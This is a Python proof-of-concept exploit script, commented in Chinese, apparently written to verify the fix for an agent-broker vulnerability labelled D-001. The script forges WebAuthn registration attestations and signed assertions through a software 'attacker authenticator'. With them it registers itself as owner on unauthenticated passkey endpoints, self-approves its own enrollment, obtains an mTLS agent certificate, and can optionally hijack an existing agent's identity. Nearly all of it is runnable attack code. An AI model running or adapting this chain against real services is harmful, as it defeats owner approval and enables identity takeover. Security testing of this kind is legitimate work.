#!/usr/bin/env python3
"""D-001 活性证明（注册门禁漏洞；修复验证见 broker/tests/test_d001_registration_gate.py）。

攻击假设：passkey 注册端点（/enroll/{eid}/begin-registration 等 4 个镜像）公开无认证
→ LAN 任意设备可自注册「所有者凭证」→ 自我批准入驻 → 获得 agent 身份（mTLS 证书）。
加分攻击（--hijack-target）：用现有 agent 代号提交入驻，利用 fps 追加轮换语义直接接管该身份。

本脚本是纯 HTTP 攻击（无任何浏览器/真 WebAuthn 硬件）——伪造 attestation/assertion
与真实 authenticator 产物在服务端不可区分，证明攻击不需要物理设备。

修复前预期：全链走通（exit 0，输出 [ATTACK-SUCCESS]）。
修复后预期：begin-registration 返回 401（exit 2，输出 [ATTACK-BLOCKED]）。
--stage probe：只探测注册端点认证态（修复后对生产验证闭合用，零残留——不提交入驻）。

用法：
  poc_d001.py --browser-url https://localhost:9543 [--agent-port 19544]
              [--agent-id poc-evil] [--hijack-target etest-alpha] [--stage full|probe]
"""
import argparse
import base64
import datetime
import hashlib
import json
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

import cbor2
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import NameOID


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def unb64u(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


class AttackerAuthenticator:
    """攻击者的假 authenticator：ES256 密钥对，可产出服务端无法与真品区分的
    registration attestation（fmt=none）与 assertion 签名。"""

    def __init__(self, rp_id: str, origin: str):
        self._key = ec.generate_private_key(ec.SECP256R1())
        self.rp_id, self.origin = rp_id, origin
        self.cred_id = hashlib.sha256(b"poc-d001-attacker-cred").digest()[:16]
        self._sc = 0

    def _cose_pub(self) -> bytes:
        n = self._key.public_key().public_numbers()
        return cbor2.dumps({1: 2, 3: -7, -1: 1,
                            -2: n.x.to_bytes(32, "big"), -3: n.y.to_bytes(32, "big")})

    def _auth_data(self, flags: int, extra: bytes = b"") -> bytes:
        self._sc += 1
        rp_hash = hashlib.sha256(self.rp_id.encode()).digest()
        return rp_hash + bytes([flags]) + self._sc.to_bytes(4, "big") + extra

    def registration_credential(self, challenge_b64: str) -> dict:
        """伪造 navigator.credentials.create() 产物（attestation=none）。"""
        cdj = json.dumps({"type": "webauthn.create", "challenge": challenge_b64,
                          "origin": self.origin, "crossOrigin": False},
                         separators=(",", ":")).encode()
        # attested credential data：aaguid(16全零)+credIdLen(2)+credId+COSE pubkey；flags=AT|UV|UP
        extra = b"\x00" * 16 + len(self.cred_id).to_bytes(2, "big") + self.cred_id + self._cose_pub()
        auth_data = self._auth_data(0x45, extra)
        att_obj = cbor2.dumps({"fmt": "none", "attStmt": {}, "authData": auth_data})
        return {"id": b64u(self.cred_id), "rawId": b64u(self.cred_id), "type": "public-key",
                "response": {"clientDataJSON": b64u(cdj), "attestationObject": b64u(att_obj),
                             "transports": ["usb"]}}

    def assertion_credential(self, challenge_bytes: bytes) -> dict:
        """伪造 navigator.credentials.get() 产物（批准断言）。"""
        cdj = json.dumps({"type": "webauthn.get", "challenge": b64u(challenge_bytes),
                          "origin": self.origin, "crossOrigin": False},
                         separators=(",", ":")).encode()
        auth_data = self._auth_data(0x05)  # UP|UV
        sig = self._key.sign(auth_data + hashlib.sha256(cdj).digest(), ec.ECDSA(hashes.SHA256()))
        return {"id": b64u(self.cred_id), "rawId": b64u(self.cred_id), "type": "public-key",
                "response": {"clientDataJSON": b64u(cdj), "authenticatorData": b64u(auth_data),
                             "signature": b64u(sig), "userHandle": None}}

    def make_csr_pem(self, common_name: str) -> bytes:
        subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, common_name)])
        csr = x509.CertificateSigningRequestBuilder().subject_name(subject).sign(
            self._key, hashes.SHA256())
        return csr.public_bytes(serialization.Encoding.PEM)


def http(method, url, body=None, headers=None, ctx=None, timeout=15):
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def page_challenge(html: str) -> str:
    """从公开页面的 page-data 提取 WebAuthn challenge（页面本就公开内嵌——攻击者直接读）。"""
    marker = '<script type="application/json" id="page-data">'
    i = html.find(marker)
    if i < 0:
        raise SystemExit("[FATAL] 页面未找到 page-data（页面结构变化？）")
    j = html.find("</script>", i)
    data = json.loads(html[i + len(marker):j])
    opts = data.get("getOpts") or data.get("opts") or {}
    chal = opts.get("challenge")
    if not chal:
        raise SystemExit("[FATAL] page-data 无 challenge（请求可能已非 pending）")
    return chal


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--browser-url", default="https://localhost:9543")
    ap.add_argument("--agent-port", type=int, default=None)
    ap.add_argument("--agent-id", default=None)
    ap.add_argument("--hijack-target", default=None, help="现有 agent 代号（演示 fps 追加接管）")
    ap.add_argument("--rp-id", default=None)
    ap.add_argument("--stage", choices=["full", "probe"], default="full")
    ap.add_argument("--code", default=None)
    a = ap.parse_args()

    base = a.browser_url.rstrip("/")
    host_port = urllib.parse.urlparse(base)
    host = host_port.hostname
    port = host_port.port
    rp_id = a.rp_id or host
    origin = f"https://{host}:{port}"
    agent_id = a.agent_id or f"poc-evil-{int(time.time()) % 100000}"
    code = a.code or base64.urlsafe_b64encode(datetime.datetime.now().isoformat().encode() + b"s" * 7).decode()[:24]

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    atk = AttackerAuthenticator(rp_id, origin)
    print(f"[*] target={base} rp_id={rp_id} origin={origin} agent_id={agent_id}")
    print(f"[*] 攻击者密钥指纹(cred_id)={b64u(atk.cred_id)}")

    # --- 阶段 0：注册端点认证态探测（probe 模式到此为止，零残留） ---
    st, body = http("POST", f"{base}/enroll/probe-nonexistent/begin-registration", ctx=ctx)
    print(f"[*] 探测未知 eid 的 begin-registration → HTTP {st}")
    if st == 401:
        print("[ATTACK-BLOCKED] 注册端点已要求管理员会话——D-001 已修复")
        sys.exit(2)
    if a.stage == "probe":
        print(f"[WARN] 注册端点仍公开（HTTP {st}）——D-001 未修复")
        sys.exit(1)

    # --- 阶段 1：提交入驻（开放端点，设计如此；配对码是攻击者自己的，人肉核验闸形同虚设） ---
    csr = atk.make_csr_pem(f"agent-{agent_id}")
    st, body = http("POST", f"{base}/enroll",
                    json.dumps({"agent_id": agent_id, "csr_pem": csr.decode(), "code": code}), ctx=ctx)
    print(f"[*] POST /enroll → HTTP {st}")
    if st != 200:
        print(f"[FATAL] 入驻提交被拒：{body[:300]}")
        sys.exit(1)
    eid = json.loads(body)["eid"]
    print(f"[+] 入驻请求已提交 eid={eid}（配对码=攻击者自持，无需所有者参与）")

    # --- 阶段 2：从公开授权页读 challenge → 调公开注册端点 → 自注册「所有者凭证」 ---
    st, html = http("GET", f"{base}/enroll/{eid}", ctx=ctx)
    chal = page_challenge(html)
    print(f"[*] 授权页 challenge（页面公开内嵌）={chal[:16]}…")
    st, body = http("POST", f"{base}/enroll/{eid}/begin-registration", ctx=ctx)
    print(f"[*] begin-registration（无认证）→ HTTP {st}")
    if st != 200:
        print(f"[FATAL] 意外状态：{body[:300]}")
        sys.exit(1)
    opts = json.loads(body)
    reg_cred = atk.registration_credential(opts["options"]["challenge"])
    st, body = http("POST", f"{base}/enroll/{eid}/finish-registration",
                    json.dumps({"state": opts["state"], "credential": reg_cred}), ctx=ctx)
    print(f"[*] finish-registration（伪造 attestation）→ HTTP {body[:200]}")
    if st != 200:
        print("[FATAL] 注册失败——服务端拒绝了伪造凭证？")
        sys.exit(1)
    print("[+] 攻击者凭证已注册为「所有者 passkey」（全局生效，可批准任何请求）")

    # --- 阶段 3：自我批准（伪造断言，challenge 来自公开页面） ---
    assertion = atk.assertion_credential(unb64u(chal))
    st, body = http("POST", f"{base}/enroll/{eid}/verify",
                    json.dumps({"credential": assertion}), ctx=ctx)
    print(f"[*] verify（自我批准）→ HTTP {st} {body[:200]}")
    if st != 200:
        print("[FATAL] 自我批准失败")
        sys.exit(1)
    print("[ATTACK-SUCCESS] 入驻已自我批准——「所有者是唯一批准人」原则被绕过")

    # --- 阶段 4：领取证书（配对码轮询）→ mTLS whoami ---
    for i in range(5):
        st, body = http("GET", f"{base}/enroll/{eid}/status?code={urllib.parse.quote(code)}", ctx=ctx)
        view = json.loads(body)
        if view.get("status") in ("approved", "delivered") and view.get("cert_pem"):
            break
        time.sleep(1)
    if not view.get("cert_pem"):
        print(f"[FATAL] 证书领取失败：{body[:200]}")
        sys.exit(1)
    cert_pem, ca_pem = view["cert_pem"].encode(), view["ca_pem"].encode()
    print(f"[+] 已领取 agent 证书 + CA（cert {len(cert_pem)}B / ca {len(ca_pem)}B）")

    agent_port = a.agent_port
    if agent_port is None:
        # 默认推断：browser 端口 -1（本地 9543→19544 不成立，生产 9443→19443 也不成立）——必须显式
        print("[FATAL] 请显式指定 --agent-port（mTLS 端口与浏览器端口无固定偏移）")
        sys.exit(1)
    import tempfile, os
    with tempfile.NamedTemporaryFile(suffix=".pem", delete=False) as f:
        f.write(cert_pem); cert_path = f.name
    key_pem = atk._key.private_bytes(serialization.Encoding.PEM,
                                      serialization.PrivateFormat.PKCS8,
                                      serialization.NoEncryption())
    with tempfile.NamedTemporaryFile(suffix=".pem", delete=False) as f:
        f.write(key_pem); key_path = f.name
    os.chmod(key_path, 0o600)
    mtls_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    mtls_ctx.load_cert_chain(cert_path, key_path)
    mtls_ctx.check_hostname = False
    mtls_ctx.verify_mode = ssl.CERT_NONE
    agent_url = f"https://{host}:{agent_port}/api/v1/whoami"
    try:
        st, body = http("GET", agent_url, ctx=mtls_ctx)
        print(f"[*] mTLS whoami → HTTP {st} {body[:200]}")
        if st == 200:
            print(f"[ATTACK-SUCCESS] 攻击者以 {agent_id} 身份通过 mTLS——完整接管链成立")
        else:
            print("[WARN] whoami 非 200（证书已签发但 mTLS 层拒绝？检查注册表）")
    finally:
        os.unlink(cert_path); os.unlink(key_path)

    # --- 阶段 5（可选）：接管现有 agent —— fps 追加轮换语义 ---
    if a.hijack_target:
        tgt = a.hijack_target
        st, body = http("POST", f"{base}/enroll",
                        json.dumps({"agent_id": tgt, "csr_pem": atk.make_csr_pem(f"agent-{tgt}").decode(),
                                    "code": code}), ctx=ctx)
        print(f"[*] 用现有代号 {tgt} 提交入驻 → HTTP {st}")
        if st != 200:
            print(f"[WARN] 提交被拒：{body[:200]}")
        else:
            eid2 = json.loads(body)["eid"]
            st, html = http("GET", f"{base}/enroll/{eid2}", ctx=ctx)
            chal2 = page_challenge(html)
            st, body = http("POST", f"{base}/enroll/{eid2}/begin-registration", ctx=ctx)
            opts2 = json.loads(body)
            st, body = http("POST", f"{base}/enroll/{eid2}/finish-registration",
                            json.dumps({"state": opts2["state"],
                                        "credential": atk.registration_credential(opts2["options"]["challenge"])}), ctx=ctx)
            if st != 200:
                print(f"[WARN] 二次注册失败：{body[:200]}")
            else:
                st, body = http("POST", f"{base}/enroll/{eid2}/verify",
                                json.dumps({"credential": atk.assertion_credential(unb64u(chal2))}), ctx=ctx)
                print(f"[*] 自我批准 {tgt} 入驻 → HTTP {st}")
                if st == 200:
                    print(f"[ATTACK-SUCCESS] 现有 agent「{tgt}」的 fps 已追加攻击者指纹——身份接管完成")


if __name__ == "__main__":
    main()
